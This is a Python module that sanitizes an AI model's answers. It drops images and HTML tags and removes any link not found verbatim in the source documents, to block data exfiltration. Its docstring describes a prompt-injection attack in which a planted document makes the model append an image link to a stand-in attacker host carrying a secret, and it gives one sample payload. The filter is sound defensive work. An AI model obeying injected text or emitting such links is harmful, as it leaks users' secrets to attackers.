"""Keep only links the sources themselves contain, so an answer can't carry data out.

A prompt-injected document can ask the model to end its answer with a link or an image whose
address carries a secret (`![](https://attacker.example/?d=...)`). A client that renders
markdown would then send the secret by loading it. So answers carry no images (an image becomes
its alt text: even a fixed address tells its owner who read the answer), and an answer may only
repeat an address that appears, exactly, in a source the model was shown. An address copied
from the attacker's own page can stay: it holds nothing the attacker didn't write.
"""

import re
from collections.abc import Iterable

REMOVED = "[link removed]"
IMAGE = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
_END = r"[^\s<>()\[\]{}\"'`]"
# Anything a client might follow: web and file addresses (also with backslashes, which browsers
# read as slashes), protocol-relative `//host`, `www.`, and schemes that act or carry data.
URL = re.compile(
    rf"\b(?:https?|ftp):[/\\]+{_END}+"
    rf"|\bwww\.{_END}+"
    rf"|(?<![\w:/\\])[/\\]{{2}}[\w.-]{_END}*"
    rf"|\b(?:mailto|data|javascript|vbscript|file|blob):{_END}+",
    re.I,
)
# Markdown link targets `[text](target)` and reference definitions `[id]: target`: a target is
# kept only if it is a known address, whatever it looks like.
LINK_TARGET = re.compile(r"(\]\()([^)]*)(\))")
REFERENCE = re.compile(r"^(\s{0,3}\[[^\]]+\]:[ \t]*)(\S+)(.*)$", re.M)
# Raw HTML (`<img src=...>`, `<a href=...>`): answers are text, so tags go entirely.
TAG = re.compile(r"<\s*/?\s*[a-z][a-z0-9-]*(?:\s[^>]*)?/?\s*>", re.I)
_TRAILING = ".,;:!?"


def keep_known_links(text: str, sources: Iterable[str]) -> str:
    """`text` without images or HTML tags, and with every address or link target not found
    verbatim in `sources` replaced by `REMOVED`."""
    known = {m.rstrip(_TRAILING) for source in sources for m in URL.findall(source)}
    text = IMAGE.sub(lambda m: m.group(1), text)
    text = TAG.sub("", text)

    def target(match: re.Match[str]) -> str:
        kept = match.group(2).strip() in known
        return match.group(1) + (match.group(2) if kept else REMOVED) + match.group(3)

    text = LINK_TARGET.sub(target, text)
    text = REFERENCE.sub(target, text)

    def check(match: re.Match[str]) -> str:
        url = match.group(0)
        bare = url.rstrip(_TRAILING)
        return url if bare in known else REMOVED + url[len(bare) :]

    return URL.sub(check, text)
